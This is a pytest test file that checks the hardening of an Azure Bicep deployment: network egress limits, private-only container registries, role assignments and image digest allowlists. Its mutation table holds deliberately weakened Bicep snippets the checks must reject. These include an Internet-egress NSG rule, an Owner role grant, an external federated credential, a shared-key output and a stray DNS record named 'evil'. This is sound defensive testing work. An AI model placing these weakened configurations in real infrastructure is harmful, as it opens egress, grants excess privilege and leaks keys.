# AB#36 binding pass: edge cases of the helpers the hardening added, as fast unit tests.
@pytest.mark.parametrize("key, ok", [
    ("image", True), ("_x9", True), ("Image", True),
    ("", False),                          # an empty key
    ("image ", False), (" image", False), ("\timage", False), ("image\0", False),
    ("image\n", False),                   # `$` would let a trailing newline through; fullmatch does not
    ("9image", False), ("im-age", False), ("im.age", False), ("im age", False),
    ("ımage", False), ("ｉmage", False), ("imagе", False),   # dotless i, fullwidth i, Cyrillic e
])
def test_aca_key_is_a_full_match_identifier(key, ok):
    """AB#36 (S-LOW-1): ACA_KEY must match the whole key, ASCII letters only, so a lookalike or a
    padded `image` is not an identifier."""
    assert bool(ACA_KEY.fullmatch(key)) is ok


@pytest.mark.parametrize("text", [
    '{"a": {"b": 1, "b": 2}}',                        # nested
    '{"a": [{"b": 1, "b": 2}]}',                      # inside an array of objects
    '{"a": [[{"image": "x", "image": "y"}]]}',        # two arrays deep
    '[{"k": 1, "k": 1}]',                             # equal values still count
    '{"a": [NaN]}', '{"a": {"b": Infinity}}',         # constants nested
])
def test_compiled_json_refuses_nested_duplicates_and_constants(text):
    """AB#36: the strictness holds at every depth, not only at the top level."""
    with pytest.raises(AssertionError, match=r"not plain JSON"):
        _load_compiled_json(text)


def test_compiled_json_keys_that_differ_only_in_case_are_not_duplicates_here():
    """The loader refuses exact duplicates only; case-folded clashes are the contract's rule 1."""
    assert _load_compiled_json('{"image": 1, "Image": 2}') == {"image": 1, "Image": 2}


_DIGEST = "r.io/a@sha256:" + "0" * 64


@pytest.mark.parametrize("node, expected", [
    ({"image": {"a": "b"}}, [{"a": "b"}]),
    ({"IMAGE": 5}, [5]),                                         # key matched case-insensitively
    ({"x": {"Image": None}}, [None]),
    ({"x": [{"image": ["t"]}]}, [["t"]]),
    ({"x": [_DIGEST]}, [_DIGEST]),                               # a digest string in a list
    ({"x": [_DIGEST.upper()]}, [_DIGEST.upper()]),
    ({"x": [5, None, {"y": "plain"}]}, []),                      # a non-string under a non-image key is no image
])
def test_image_ref_values_yields_every_image_shape(node, expected):
    assert list(_image_ref_values(node)) == expected


@pytest.mark.parametrize("ref", [None, 5, True, ["mcr.microsoft.com/a@sha256:" + "0" * 64], {"r": "x"}, b"x"])
def test_check_image_ref_refuses_a_non_string(ref):
    allowlist = image_allowlist.parse_image_allowlist(IMAGE_ALLOWLIST_FILE.read_text())
    with pytest.raises(AssertionError, match=r"image reference is not a string"):
        _check_image_ref(ref, allowlist)


@pytest.mark.parametrize("rtype", ["Microsoft.ContainerInstance/containerGroups", "MICROSOFT.CONTAINERINSTANCE/containerGroups",
                                   "microsoft.web/Sites", "Microsoft.Web/sites/slots", "Microsoft.App/sessionPools",
                                   "Microsoft.Resources/deploymentScripts", "Microsoft.ContainerRegistry/registries/Tasks",
                                   "Microsoft.Batch/batchAccounts", "Microsoft.MachineLearningServices/workspaces",
                                   # fix round 2 (S3): types the round-1 list of image-bearing types missed
                                   "Microsoft.AppPlatform/Spring/apps/deployments", "Microsoft.Compute/virtualMachines/runCommands",
                                   "Microsoft.Compute/virtualMachines/extensions", "Microsoft.Compute/virtualMachineScaleSets",
                                   "Microsoft.ContainerRegistry/registries/buildTasks", "Microsoft.RedHatOpenShift/openShiftClusters",
                                   "Microsoft.ServiceFabric/managedClusters/applications", "Microsoft.ServiceFabricMesh/applications",
                                   "Microsoft.KubernetesConfiguration/fluxConfigurations", "Microsoft.Kubernetes/connectedClusters",
                                   "Microsoft.HybridContainerService/provisionedClusterInstances", "Microsoft.App/builders",
                                   "Microsoft.App/containerApps", "Microsoft.App/containerApps/sourceControls",
                                   "Microsoft.Web/containerApps", "Microsoft.App/jobs/detectors",
                                   "Microsoft.Network/virtualNetworks/subnets"])
def test_types_not_reviewed_for_images_are_refused_whatever_their_case(rtype):
    """AB#36 (S-LOW-5; fix round 2, S3): the image check admits only IMAGE_REVIEWED_TYPES, matched
    exactly after case-folding, as ARM matches types. A type that is not on it fails whether or
    not anyone has thought of it as image-bearing (a child type of a reviewed type included)."""
    tpl = copy.deepcopy(_build(MAIN)[0])
    assert isinstance(tpl["resources"], dict)
    tpl["resources"]["tripwire"] = {"type": rtype, "name": "x", "properties": {}}
    with pytest.raises(AssertionError, match=r"resource type not reviewed for container images: "):
        _check_image_allowlist(tpl)


def test_image_reviewed_types_are_exactly_what_the_tree_declares():
    """AB#36 fix round 2 (S3): IMAGE_REVIEWED_TYPES holds no type the tree does not use, so a type
    is reviewed in the change that adds it, not ahead of it; and a reviewed type in another case is
    the same type to the check, as it is to ARM."""
    tpl = copy.deepcopy(_build(MAIN)[0])
    used = {str(r.get("type")).casefold() for r, _, _ in _tree(tpl)}
    assert used == IMAGE_REVIEWED_TYPES, (f"reviewed types drifted: unreviewed {sorted(used - IMAGE_REVIEWED_TYPES)}, "
                                          f"unused {sorted(IMAGE_REVIEWED_TYPES - used)}")
    assert isinstance(tpl["resources"], dict)
    tpl["resources"]["recased"] = {"type": "MICROSOFT.NETWORK/virtualnetworks", "name": "vnet-x", "properties": {}}
    _check_image_allowlist(tpl)


def _tpl(**sections) -> dict:
    return {"parameters": {}, "variables": {}, "outputs": {}, "resources": [], **sections}


@pytest.mark.parametrize("section, entries", [
    ("parameters", {"Straße": {}, "STRASSE": {}}),       # ss/SS: casefold folds it, lower() does not
    ("parameters", {"Name": {}, "name": {}}),
    ("variables", {"a": 1, "A": 2}),
    ("outputs", {"Out": {}, "out": {}}),
    ("resources", {"vm": {"type": "T/x", "name": "a"}, "VM": {"type": "T/x", "name": "b"}}),
])
def test_case_folded_names_refuses_two_symbols_equal_after_casefold(section, entries):
    with pytest.raises(AssertionError, match=r"equal after case-folding"):
        _check_case_folded_names(_tpl(**{section: entries}))


def test_case_folded_names_refuses_a_clash_in_a_nested_template_and_in_passed_parameters():
    def module(passed, inner=None):
        return {"type": "Microsoft.Resources/deployments", "name": "m", "properties": {
            "parameters": passed, "template": inner if inner is not None else _tpl()}}
    with pytest.raises(AssertionError, match=r"equal after case-folding in the parameters of m"):
        _check_case_folded_names(_tpl(resources=[module({"p": {"value": 1}}, _tpl(parameters={"p": {}, "P": {}}))]))
    with pytest.raises(AssertionError, match=r"equal after case-folding in the parameters m is passed"):
        _check_case_folded_names(_tpl(resources=[module({"Straße": {"value": 1}, "STRASSE": {"value": 2}})]))


def test_case_folded_names_refuses_one_resource_declared_under_two_spellings():
    a = {"type": "Microsoft.Network/virtualNetworks", "name": "vnet"}
    b = {"type": "microsoft.network/VirtualNetworks", "name": "VNET"}
    with pytest.raises(AssertionError, match=r"the resources main declares"):
        _check_case_folded_names(_tpl(resources=[a, b]))
    # an `existing` reference is not a declaration, and a different type is a different resource
    _check_case_folded_names(_tpl(resources=[a, {**b, "existing": True}]))
    _check_case_folded_names(_tpl(resources=[a, {"type": "Microsoft.Network/subnets", "name": "vnet"}]))
    _check_case_folded_names(_tpl(parameters={"a": {}, "b": {}}, variables={"c": 1}))


# --------------------------------------------------------------------------- placement


def test_main_is_subscription_scope_and_creates_the_one_rg():
    tpl, _ = _build(MAIN)
    assert "subscriptionDeploymentTemplate" in tpl["$schema"]
    assert tpl["variables"]["resourceGroupName"] == "rg-fap-agent-poc"
    assert tpl["variables"]["location"] == "swedencentral"
    _check_placement(tpl)


def test_region_is_single_sourced():
    """A source lint (authoring discipline); the deployed placement is _check_placement."""
    _check_region_literals(MAIN)
    # The one non-region placement value: only private DNS zones and their links use it.
    assert _const("globalLocation") == "global"


# --------------------------------------------------------------------------- tree contract


def test_resource_inventory_is_exactly_the_allowlist():
    tpl, _ = _build(MAIN)
    _check_resource_inventory(tpl)


def test_nsg_rules_are_inline_only():
    tpl, _ = _build(MAIN)
    _check_no_child_security_rules(tpl)


def test_nsg_limits_egress_to_gateway_path_and_aca_platform_tags():
    """One NSG per subnet. Sandbox subnet: its own subnet, the gateway destination (443), the
    sandbox registry's private endpoint (443), the two ACA image tags and a documentary DNS
    rule (NSGs do not filter 168.63.129.16); no Entra,
    Azure Monitor, Internet or AzureCloud rule. Gateway subnet: its own subnet, the gateway
    registry's endpoint and the platform tags, plus the sandbox subnet inbound on 443. Neither
    has an ACR or Storage tag. The NSGs alone are not gateway-only (the platform tags are
    tenant-wide): WI#16's routes, firewall and DNS policy are the second layer, pinned by the
    tests below (docs/poc-design.md, "Azure runtime")."""
    tpl, _ = _build(MAIN)
    _check_network(tpl)


def test_role_assignments_are_acrpull_for_the_pull_identities_and_acrpush_for_the_push_identity_only():
    tpl, _ = _build(MAIN)
    _check_role_assignments(tpl)


def test_module_templates_are_inline():
    tpl, _ = _build(MAIN)
    _check_deployments_inline(tpl)


def test_diagnostic_setting_is_pinned_to_the_workspace_only():
    tpl, _ = _build(MAIN)
    _check_diagnostics(tpl)


def test_aca_environment_is_internal_vnet_injected_with_mtls():
    """Both environments, each on its own subnet. Also: no zone redundancy, Consumption profile
    only, logs via azure-monitor (no shared key). The diagnostic settings' workspace wiring is
    _check_diagnostics."""
    tpl, _ = _build(MAIN)
    _check_environment(tpl)


def test_only_the_gateway_environment_may_host_an_app_with_ingress():
    tpl, _ = _build(MAIN)
    _check_gateway_ingress(tpl)


def test_gateway_dns_zone_is_the_gateway_environments_domain_and_static_ip():
    tpl, _ = _build(MAIN)
    _check_gateway_dns(tpl)


def test_registry_and_workspace_have_local_auth_disabled():
    tpl, _ = _build(MAIN)
    _check_registry(tpl)
    _check_workspace(tpl)


def test_registry_is_reachable_only_through_its_private_endpoint():
    """Both registries: Premium, public network access disabled, no trusted-service bypass,
    anonymous pull on the sandbox registry only (_check_registry); one private endpoint per
    registry in the private-endpoint subnet, resolved through the privatelink.azurecr.io zone
    linked to the PoC VNet (_check_private_link)."""
    tpl, _ = _build(MAIN)
    _check_registry(tpl)
    _check_private_link(tpl)


def test_identities_are_user_assigned_managed_identities_only():
    tpl, _ = _build(MAIN)
    _check_identities(tpl)


def test_resources_are_placed_in_the_poc_region():
    tpl, _ = _build(MAIN)
    _check_placement(tpl)


def test_route_tables_send_aca_egress_to_the_firewall_and_keep_registry_endpoints_direct():
    """WI#16: each ACA subnet's route table sends 0.0.0.0/0 to the firewall's private IP (main's one
    derivation) with route propagation off, and keeps its own registry endpoints on /32 VnetLocal."""
    tpl, _ = _build(MAIN)
    _check_routes(tpl)


def test_firewall_allows_only_the_pinned_platform_fqdns_then_denies_all():
    """WI#16: Basic, application rules only, per source subnet, then deny-all; its two public IPs
    are the only ones; the routes' next hop is guarded at deployment."""
    tpl, _ = _build(MAIN)
    _check_firewall(tpl)


def test_dns_resolver_policy_blocks_everything_outside_the_exact_allowlist():
    """WI#16: `.` Block at 65000 from the first deploy (never Alert), the exact allowlist under the
    parent rule, linked to the PoC VNet before either environment exists."""
    tpl, _ = _build(MAIN)
    _check_dns_policy(tpl)


def test_flow_log_covers_the_sandbox_subnet_into_pinned_storage():
    """WI#16: one flow log on snet-aca-sandbox (in the existing Network Watcher), writing to a
    storage account without shared key or open network access."""
    tpl, _ = _build(MAIN)
    _check_flow_logs(tpl)


def test_probe_job_is_the_only_job_digest_pinned_without_identity():
    """WI#16: the probe job is the only job definition, in the sandbox environment, with no
    identity and its image pinned to PROBE_IMAGE by digest."""
    tpl, _ = _build(MAIN)
    _check_probe_job(tpl)


def test_push_host_is_a_private_hardened_vm_with_the_push_identity_only():
    """WI#27: the push host VM in snet-build, no public IP, no password login, Trusted Launch,
    encryption at host, the OS image pinned by version, the push identity alone attached (and that
    identity attachable nowhere in either ACA environment: _check_identities)."""
    tpl, _ = _build(MAIN)
    _check_push_host(tpl)
    _check_identities(tpl)


# @verifies REQ-28 R-IMAGE-ALLOWLIST
def test_req28_deployed_infrastructure_references_only_allowlisted_digests():
    """@verifies REQ-28: the deployed infrastructure shall reference only allowlisted digests.
    Every container image reference in the tree main.bicep deploys is a registry@sha256 digest on
    catalogue/images.json; a tag or an unlisted digest fails (MUTATIONS wi27-image-*)."""
    tpl, _ = _build(MAIN)
    _check_image_allowlist(tpl)


def test_no_unlisted_image_literal_in_any_bicep_source():
    """WI#27 fix round 1 (R4), alongside the REQ-28 test rather than inside it: REQ-28 is about the
    deployed infrastructure, which the tagged test judges on the compiled tree. This source lint
    also covers Bicep files main.bicep does not deploy (an unreferenced module holding a tag), so
    a tag cannot sit in infra/ waiting to be wired in (mutation wi27-orphan-module-with-a-tag)."""
    _check_source_images(MAIN)


# AB#36 spec pass: what an `image` key may hold outside Microsoft.App. The tree check reads only
# strings under an `image` key there (_image_ref_values), so a tag one level down, or a value that
# is no string at all, is never seen. Inside Microsoft.App the same shapes fail (rule 4: "every
# value under a key that case-folds to `image` ... is a literal"); the contract's own stance is
# that anything it cannot read fails closed.
_REQ28_UNLISTED_TAG = "mcr.microsoft.com/k8se/quickstart:latest"
_REQ28_STRUCTURED_IMAGE_VALUES = {
    "object-holding-a-tag": {"reference": _REQ28_UNLISTED_TAG},
    "list-of-objects-holding-a-tag": [{"name": _REQ28_UNLISTED_TAG}],
    "number": 5,
    "null": None,
}


# @verifies REQ-28 R-IMAGE-ALLOWLIST
@pytest.mark.parametrize("rtype", ["Microsoft.Compute/virtualMachines", "Microsoft.Network/virtualNetworks"])
@pytest.mark.parametrize("case", sorted(_REQ28_STRUCTURED_IMAGE_VALUES))
def test_req28_enforcement_does_not_depend_on_the_shape_of_an_image_value(case, rtype):
    """REQ-28: Enforcement does not depend on the registry or the caller - an `image` value outside
    Microsoft.App that is not a plain string (an object or a list holding a tag, a number, a null)
    cannot carry an unlisted image past the deployed-tree check; it fails closed like a tag does."""
    tpl = copy.deepcopy(_build(MAIN)[0])
    resource = next(r for r, _, _ in _tree(tpl) if r.get("type") == rtype and not r.get("existing"))
    resource["properties"]["image"] = copy.deepcopy(_REQ28_STRUCTURED_IMAGE_VALUES[case])
    with pytest.raises(AssertionError, match=r"image reference is not a string"):
        _check_image_allowlist(tpl)


# Fix round 3: positions in a Microsoft.App resource that stay literal JSON (round 1's rule, kept
# as a pin on the allowlist): no allowlisted expression path may be one of them or lie above one.
ACA_LITERAL_POSITIONS = ("properties", "properties.template", "properties.template.containers",
                         "properties.template.containers[*]", "properties.template.initContainers",
                         "properties.template.initContainers[*]")


def test_aca_expression_allowlist_is_exactly_what_the_tree_uses():
    """WI#27 fix round 3: ACA_EXPRESSION_ALLOWLIST is derived from the tree and kept minimal and
    exact. Every pinned (type, path) holds an expression in the compiled tree, every expression in
    a Microsoft.App resource sits at a pinned path, and no pinned path is, or lies above, a
    position that must stay literal JSON (ACA_LITERAL_POSITIONS). A new ACA resource or expression
    (WI#13's task jobs and gateway app) changes the allowlist on purpose, in review."""
    tpl, _ = _build(MAIN)
    used: set[tuple[str, tuple]] = set()

    def visit(node, path: tuple, rtype: str) -> None:
        if isinstance(node, dict):
            for k, v in node.items():
                visit(v, path + (k.casefold(),), rtype)
        elif isinstance(node, list):
            for v in node:
                visit(v, path + (_ITEM,), rtype)
        elif _arm_expression(node) is not None:
            used.add((rtype, path))

    for r, _, _ in _tree(tpl):
        if r.get("type", "").casefold().startswith("microsoft.app/"):
            visit(r, (), r["type"].casefold())
    pinned = set(ACA_EXPRESSION_PATHS)
    assert used == pinned, (f"ACA expression allowlist drifted: unpinned {sorted(used - pinned, key=str)}, "
                            f"unused {sorted(pinned - used, key=str)}")
    _check_aca_literal_positions(pinned)


def _check_aca_literal_positions(pinned) -> None:
    """No pinned (type, path) is an ACA_LITERAL_POSITIONS position or lies above one."""
    for rtype, path in pinned:
        for position in map(_aca_path, ACA_LITERAL_POSITIONS):
            assert position[:len(path)] != path, f"allowlisted path would admit an expression container: {rtype} {path}"


@pytest.mark.parametrize("spec", [*ACA_LITERAL_POSITIONS, "properties.template.containers[*].env",
                                  "properties.template.initContainers[*].command"])
def test_aca_literal_positions_refuse_an_allowlist_entry_at_or_above_one(spec):
    """AB#36 (R-LOW-5): the ACA_LITERAL_POSITIONS loop bites. An allowlist entry at a position that
    must stay literal JSON, or above one, fails it; one below a container (a container's `env` or
    `command`) is not its concern (the path rule and the exact-allowlist test keep those out)."""
    entry = ("microsoft.app/jobs", _aca_path(spec))
    if spec in ACA_LITERAL_POSITIONS:
        with pytest.raises(AssertionError, match=r"allowlisted path would admit an expression container: microsoft\.app/jobs"):
            _check_aca_literal_positions({*ACA_EXPRESSION_PATHS, entry})
    else:
        _check_aca_literal_positions({*ACA_EXPRESSION_PATHS, entry})


# Mutations of a scratch copy of infra/ (never the workspace); see MUTATIONS below.
_NSG_CHILD_RULE = """
resource sneaky 'Microsoft.Network/networkSecurityGroups/securityRules@2024-05-01' = {
  parent: nsg
  name: 'AllowInternetOutbound'
  properties: {
    direction: 'Outbound'
    access: 'Allow'
    priority: 150
    protocol: '*'
    sourceAddressPrefix: '*'
    sourcePortRange: '*'
    destinationAddressPrefix: 'Internet'
    destinationPortRange: '*'
  }
}
"""
_OWNER_ASSIGNMENT = """
resource owner 'Microsoft.Authorization/roleAssignments@2022-04-01' = {
  name: guid(resourceGroup().id, gateway.id, 'owner')
  properties: {
    principalId: gateway.properties.principalId
    principalType: 'ServicePrincipal'
    roleDefinitionId: subscriptionResourceId('Microsoft.Authorization/roleDefinitions', '8e3af657-a8ff-443c-a75c-2fe8c4bcb635')
  }
}
"""
_PUBLIC_IP = """
resource pip 'Microsoft.Network/publicIPAddresses@2024-05-01' = {
  name: 'pip-sneaky'
  location: location
  sku: {
    name: 'Standard'
  }
  properties: {
    publicIPAllocationMethod: 'Static'
  }
}
"""
_SECOND_NSG = """
resource nsg2 'Microsoft.Network/networkSecurityGroups@2024-05-01' = {
  name: '${nsgName}-2'
  location: location
}
"""
_LIST_KEYS_OUTPUT = """
output primarySharedKey string = workspace.listKeys().primarySharedKey
"""
_FEDERATED_CREDENTIAL = """
resource externalTrust 'Microsoft.ManagedIdentity/userAssignedIdentities/federatedIdentityCredentials@2023-01-31' = {
  parent: gateway
  name: 'external-trust'
  properties: {
    issuer: 'https://token.actions.githubusercontent.com'
    subject: 'repo:someone/else:ref:refs/heads/main'
    audiences: [
      'api://AzureADTokenExchange'
    ]
  }
}
"""
_APPEND = "<append>"
# A container app with ingress in the module's environment (WI#24 ingress pin); %s: symbol and name suffix.
_INGRESS_APP = """
resource ingressApp%s 'Microsoft.App/containerApps@2024-03-01' = {
  name: '${name}-app%s'
  location: location
  tags: tags
  properties: {
    environmentId: environment.id
    configuration: {
      ingress: {
        external: false
        targetPort: 8080
      }
    }
    template: {
      containers: [
        {
          name: 'app'
          image: 'mcr.microsoft.com/k8se/quickstart:latest'
        }
      ]
    }
  }
}
"""
# Push rights on the anonymous-pull sandbox registry: a scope map, and a token using it.
_ACR_SCOPE_MAP = """
resource pushScope 'Microsoft.ContainerRegistry/registries/scopeMaps@2025-04-01' = {
  parent: sandboxRegistry
  name: 'sandbox-push'
  properties: {
    actions: [
      'repositories/*/content/write'
    ]
  }
}
"""
_ACR_TOKEN = _ACR_SCOPE_MAP + """
resource pushToken 'Microsoft.ContainerRegistry/registries/tokens@2025-04-01' = {
  parent: sandboxRegistry
  name: 'sandbox-push'
  properties: {
    scopeMapId: pushScope.id
    status: 'enabled'
  }
}
"""
# A second record in the gateway environment's zone.
_DNS_EXTRA_RECORD = """
resource extra 'Microsoft.Network/privateDnsZones/A@2024-06-01' = {
  parent: zone
  name: 'evil'
  properties: {
    ttl: 3600
    aRecords: [
      {
        ipv4Address: '203.0.113.7'
      }
    ]
  }
}
"""
# An extra outbound rule; %s: name, priority, source prefix, destination (a Bicep expression).
_NSG_OUTBOUND_RULE = """      {
        name: '%s'
        properties: {
          direction: 'Outbound'
          access: 'Allow'
          priority: %s
          protocol: 'Tcp'
          sourceAddressPrefix: %s
          sourcePortRange: '*'
          destinationAddressPrefix: %s
          destinationPortRange: '443'
        }
      }
"""


_CREDENTIAL_VALUE_OUTPUT = """
output note string = 'InstrumentationKey=00000000-0000-0000-0000-000000000000'
"""
_OTHER_SUBNET_OUTPUT = """
output otherSubnetId string = resourceId('Microsoft.Network/virtualNetworks/subnets', vnet.name, 'snet-other')
"""
_SILENCING_BICEPCONFIG = """{
  "analyzers": {
    "core": {
      "rules": {
        "no-unused-params": {
          "level": "off"
        }
      }
    }
  }
}
"""


@dataclass(frozen=True)
class _Decoy:
    """Mutation target: a weakened COPY of `module` that main.bicep is repointed at, with the
    original module file left untouched as a decoy. A check that reads the module file in
    isolation passes on such a tree; a check on the tree main.bicep deploys must not.
    `outside`: the copy lives outside infra/ (main reaches it through a ../ path).
    `symbol`: repoint only the main.bicep module with this symbolic name (a module file that
    main deploys more than once, such as the environment module); by default every reference."""
    module: str
    outside: bool = False
    symbol: str | None = None


@dataclass(frozen=True)
class _Edits:
    """Several edits in one mutation: (file, anchor or _APPEND, replacement) each."""
    edits: tuple[tuple[str, str, str], ...]


MUTATIONS = {
    # name: (file, _Decoy or _Edits; anchor or _APPEND; replacement; check (TREE_CHECKS or
    #        SOURCE_CHECKS) that must fail; regex its message must match)
    # (a) a child rule resource adding Internet egress, next to the pinned inline rules.
    "a-child-securityRule-internet-egress": (
        "modules/network.bicep", _APPEND, _NSG_CHILD_RULE,
        "no_child_security_rules", r"child security rule resource: .*AllowInternetOutbound"),
    # (b) Owner granted in a module other than acr.bicep.
    "b-owner-assignment-in-identities-module": (
        "modules/identities.bicep", _APPEND, _OWNER_ASSIGNMENT,
        "role_assignments", r"expected 3 role assignment declarations, got 4"),
    # (b) AcrPull for a third identity (count pinned).
    "b-acrpull-third-identity": (
        "main.bicep", "      gatewayIdentityName\n    ]",
        "      gatewayIdentityName\n      'id-fap-extra'\n    ]",
        "role_assignments", r"AcrPull granted to .*'id-fap-extra'"),
    # (b) AcrPull at resource-group scope instead of the registry.
    "b-acrpull-not-scoped-to-registry": (
        "modules/acr.bicep", "    scope: registry\n", "",
        "role_assignments", r"role assignment not scoped to the registry"),
    # (c) a public IP besides the firewall's two (WI#16: the type is allowed, its count pinned).
    "c-public-ip": (
        "modules/network.bicep", _APPEND, _PUBLIC_IP,
        "resource_inventory", r"resource counts drifted: .*'Microsoft.Network/publicIPAddresses': 3"),
    # (c) a second NSG (allowed type, extra declaration).
    "c-second-nsg": (
        "modules/network.bicep", _APPEND, _SECOND_NSG,
        "resource_inventory", r"resource counts drifted: .*'Microsoft.Network/networkSecurityGroups': 5"),
    # Subnet attaches an external NAT gateway by id: no new resource, pinned subnet keys.
    "network-subnet-nat-gateway-by-id": (
        "modules/network.bicep", "            id: nsg.id\n          }\n          delegations: [",
        "            id: nsg.id\n          }\n          natGateway: {\n            id: '/subscriptions/x/resourceGroups/y/"
        "providers/Microsoft.Network/natGateways/z'\n          }\n          delegations: [",
        "network", r"subnet properties drifted: .*'natGateway'"),
    # (d) mTLS off.
    "d-mtls-disabled": (
        "modules/containerAppsEnv.bicep", "      mtls: {\n        enabled: true",
        "      mtls: {\n        enabled: false",
        "environment", r"mTLS between apps is off"),
    # (d) environment made external.
    "d-environment-external": (
        "modules/containerAppsEnv.bicep", "      internal: true", "      internal: false",
        "environment", r"environment is not internal"),
    # (e) inbound rule protocol changed (inbound protocol/ports are pinned, not only src/dst).
    "e-inbound-protocol-changed": (
        "modules/network.bicep",
        "        name: 'AllowAzureLoadBalancerInbound'\n        properties: {\n"
        "          description: 'Azure load balancer health probes (platform requirement).'\n"
        "          direction: 'Inbound'\n          access: 'Allow'\n          priority: 110\n          protocol: '*'",
        "        name: 'AllowAzureLoadBalancerInbound'\n        properties: {\n"
        "          description: 'Azure load balancer health probes (platform requirement).'\n"
        "          direction: 'Inbound'\n          access: 'Allow'\n          priority: 110\n          protocol: 'Tcp'",
        "network", r"Inbound AllowAzureLoadBalancerInbound: \('Allow', 110, 'Tcp'"),
    # (e) inbound destination port changed.
    "e-inbound-port-changed": (
        "modules/network.bicep",
        "          sourceAddressPrefix: 'AzureLoadBalancer'\n          sourcePortRange: '*'\n"
        "          destinationAddressPrefix: infraSubnetPrefix\n          destinationPortRange: '*'",
        "          sourceAddressPrefix: 'AzureLoadBalancer'\n          sourcePortRange: '*'\n"
        "          destinationAddressPrefix: infraSubnetPrefix\n          destinationPortRange: '22'",
        "network", r"Inbound AllowAzureLoadBalancerInbound: .*'22'\) !="),
    # Diagnostic setting gains a second sink (storage account by id).
    "diag-extra-storage-sink": (
        "modules/containerAppsEnv.bicep", "    workspaceId: logAnalyticsWorkspaceId\n",
        "    workspaceId: logAnalyticsWorkspaceId\n    storageAccountId: '/subscriptions/x/resourceGroups/y/"
        "providers/Microsoft.Storage/storageAccounts/z'\n",
        "diagnostics", r"diagnostic setting sinks drifted: .*'storageAccountId'"),
    # Diagnostic setting stops collecting the sandbox console logs.
    "diag-console-logs-disabled": (
        "modules/containerAppsEnv.bicep", "        category: 'ContainerAppConsoleLogs'\n        enabled: true",
        "        category: 'ContainerAppConsoleLogs'\n        enabled: false",
        "diagnostics", r"diagnostic log categories drifted: .*'ContainerAppConsoleLogs': False"),
    # Decoy modules: main.bicep deploys a weakened copy, the original module file is unchanged.
    "decoy-acr-admin-user-enabled": (
        _Decoy("modules/acr.bicep"), "    adminUserEnabled: false\n    // Off on this registry",
        "    adminUserEnabled: true\n    // Off on this registry",
        "registry", r"gateway registry admin user is enabled: True"),
    "decoy-acr-sku-standard": (
        _Decoy("modules/acr.bicep"), "  name: name\n  location: location\n  tags: tags\n  sku: {\n    name: 'Premium'",
        "  name: name\n  location: location\n  tags: tags\n  sku: {\n    name: 'Standard'",
        "registry", r"gateway registry SKU drifted: \{'name': 'Standard'\}"),
    # WI#17: the registry's only path is its private endpoint.
    "decoy-acr-public-network-access": (
        _Decoy("modules/acr.bicep"), "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'", "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Enabled'",
        "registry", r"gateway registry public network access is not disabled: 'Enabled'"),
    "decoy-acr-trusted-service-bypass": (
        _Decoy("modules/acr.bicep"), "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'None'",
        "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'AzureServices'",
        "registry", r"gateway registry trusted-service bypass is not None: 'AzureServices'"),
    "decoy-acr-network-rule-set": (
        _Decoy("modules/acr.bicep"),
        "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'None'\n    zoneRedundancy: 'Disabled'\n",
        "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'None'\n    zoneRedundancy: 'Disabled'\n"
        "    networkRuleSet: {\n      defaultAction: 'Allow'\n    }\n",
        "registry", r"gateway registry properties drifted: .*'networkRuleSet'"),
    "decoy-acr-dedicated-data-endpoint": (
        _Decoy("modules/acr.bicep"), "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n", "    // endpoint serves the regional data endpoint either way.\n    dataEndpointEnabled: false\n".replace("dataEndpointEnabled: false", "dataEndpointEnabled: true"),
        "registry", r"gateway registry properties drifted: .*'dataEndpointEnabled': True"),
    # WI#24: anonymous pull belongs to the sandbox registry alone; everything else is pinned on it too.
    "decoy-acr-gateway-anonymous-pull": (
        _Decoy("modules/acr.bicep"), "    anonymousPullEnabled: false", "    anonymousPullEnabled: true",
        "registry", r"gateway registry anonymous pull is not off: True"),
    "decoy-acr-sandbox-public-network-access": (
        _Decoy("modules/acr.bicep"), "    // Requested off, as on the gateway registry (same WI#13 read-back item).\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'", "    // Requested off, as on the gateway registry (same WI#13 read-back item).\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Enabled'",
        "registry", r"sandbox registry public network access is not disabled: 'Enabled'"),
    "decoy-acr-sandbox-trusted-service-bypass": (
        _Decoy("modules/acr.bicep"), "    // Requested off, as on the gateway registry (same WI#13 read-back item).\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'None'",
        "    // Requested off, as on the gateway registry (same WI#13 read-back item).\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'AzureServices'",
        "registry", r"sandbox registry trusted-service bypass is not None: 'AzureServices'"),
    "decoy-acr-sandbox-admin-user": (
        _Decoy("modules/acr.bicep"), "    adminUserEnabled: false\n    anonymousPullEnabled: true",
        "    adminUserEnabled: true\n    anonymousPullEnabled: true",
        "registry", r"sandbox registry admin user is enabled: True"),
    "decoy-acr-sandbox-export-enabled": (
        _Decoy("modules/acr.bicep"),
        "    // Requested off, as on the gateway registry (same WI#13 read-back item).\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'None'\n    zoneRedundancy: 'Disabled'\n"
        "    policies: {\n      exportPolicy: {\n        status: 'disabled'",
        "    // Requested off, as on the gateway registry (same WI#13 read-back item).\n    dataEndpointEnabled: false\n" + "    publicNetworkAccess: 'Disabled'\n    networkRuleBypassOptions: 'None'\n    zoneRedundancy: 'Disabled'\n"
        "    policies: {\n      exportPolicy: {\n        status: 'enabled'",
        "registry", r"sandbox registry export policy is not disabled"),
    "acr-sandbox-scope-map": (
        "modules/acr.bicep", _APPEND, _ACR_SCOPE_MAP,
        "resource_inventory", r"resource types drifted: unexpected \['Microsoft.ContainerRegistry/registries/scopeMaps'\]"),
    "acr-sandbox-token": (
        "modules/acr.bicep", _APPEND, _ACR_TOKEN,
